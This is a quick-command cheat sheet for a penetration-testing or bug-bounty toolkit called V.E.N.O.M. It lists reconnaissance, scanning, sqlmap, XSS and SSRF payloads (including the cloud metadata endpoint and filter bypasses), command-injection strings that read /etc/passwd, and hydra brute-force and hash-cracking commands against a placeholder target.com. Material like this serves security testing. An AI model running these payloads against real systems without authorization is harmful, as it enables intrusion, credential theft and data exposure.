# V.E.N.O.M - Quick Commands Reference

## V.E.N.O.M Router

```bash
# Router entrypoint
./scripts/venom.sh help
./scripts/venom.sh start example.com
./scripts/venom.sh context summary
./scripts/venom.sh scope list
./scripts/venom.sh search web "SQL injection"
```

## Reconnaissance

```bash
# WHOIS
whois target.com

# DNS Enumeration
dig target.com A
dig target.com MX
dig target.com NS
dig target.com TXT
dig target.com ANY

# Subdomain Discovery
subfinder -d target.com -o subdomains.txt
amass enum -passive -d target.com
curl -s "https://crt.sh/?q=%.target.com&output=json" | jq '.[].name_value'

# Email Harvesting
theHarvester -d target.com -b all

# GitHub Recon
# Use GitHub search for:
#   filename:package.json
#   filename:.env
#   password= in code
```

## Scanning

```bash
# Port Scanning
nmap -sV target.com                    # Basic scan
nmap -p- target.com                    # Full ports
nmap -sC -sV -oA nmap_results target.com  # Aggressive
nmap -sU target.com                     # UDP scan

# Web Scanning
nikto -h https://target.com
nuclei -u https://target.com -severity high,critical
gobuster dir -u https://target.com -w /usr/share/wordlists/dirb/common.txt
ffuf -u https://target.com/FUZZ -w wordlist.txt

# Nuclei Templates
nuclei -update-templates
nuclei -l urls.txt -t cves/
nuclei -u https://target.com -t exposures/
```

## Attack Vectors

### SQL Injection
```bash
sqlmap -u "https://target.com/page?id=1" --batch
sqlmap -u "https://target.com/page?id=1" --dbs
sqlmap -u "https://target.com/page?id=1" -D dbname --tables
sqlmap -r request.txt --batch
```

### XSS
```bash
# Manual Payloads
<script>alert(document.domain)</script>
<img src=x onerror=alert(1)>
<svg/onload=alert('XSS')>

# Tools
xsstrike -u "https://target.com/search?q=test"
```

### SSRF
```bash
# AWS Metadata
http://169.254.169.254/latest/meta-data/
http://169.254.169.254/latest/user-data/

# Localhost
http://127.0.0.1:80
http://localhost:8080

# Filter Bypass
http://127。0。0。1  # Fullwidth
http://127.1/        # Short form
http://2130706433/   # Decimal
```

### Command Injection
```bash
# Linux
; ls -la
`whoami`
$(whoami)
| cat /etc/passwd
&& whoami

# Windows
type C:\windows\win.ini
& dir
| dir
```

## Password Attacks

```bash
# SSH Brute Force
hydra -l admin -P passwords.txt ssh://target.com

# Web Form
hydra -l admin -P passwords.txt target.com http-post-form "/login:user=^USER^&pass=^PASS^:Invalid"

# Hash Cracking
john --wordlist=rockyou.txt hashes.txt
hashcat -m 0 -a 0 hashes.txt wordlist.txt
```

## API Testing

```bash
# GraphQL Introspection
curl -X POST https://api.target.com/graphql \
  -H "Content-Type: application/json" \
  -d '{"query":"{ __schema { types { name } } }"}'

# REST Endpoints
ffuf -u https://api.target.com/FUZZ -w api-wordlist.txt
```

## Cloud

```bash
# AWS S3 Buckets
aws s3 ls s3://bucket-name/
aws s3 cp file.txt s3://bucket-name/

# Azure
az vm list
az storage account list

# GCP
gcloud compute instances list
gsutil ls gs://bucket-name/
```

## Reporting

```bash
# Generate markdown
/report generate markdown

# Generate HTML
/report generate html

# Generate JSON
/report generate json

# Save
/report save ~/bugbounty/reports/
```
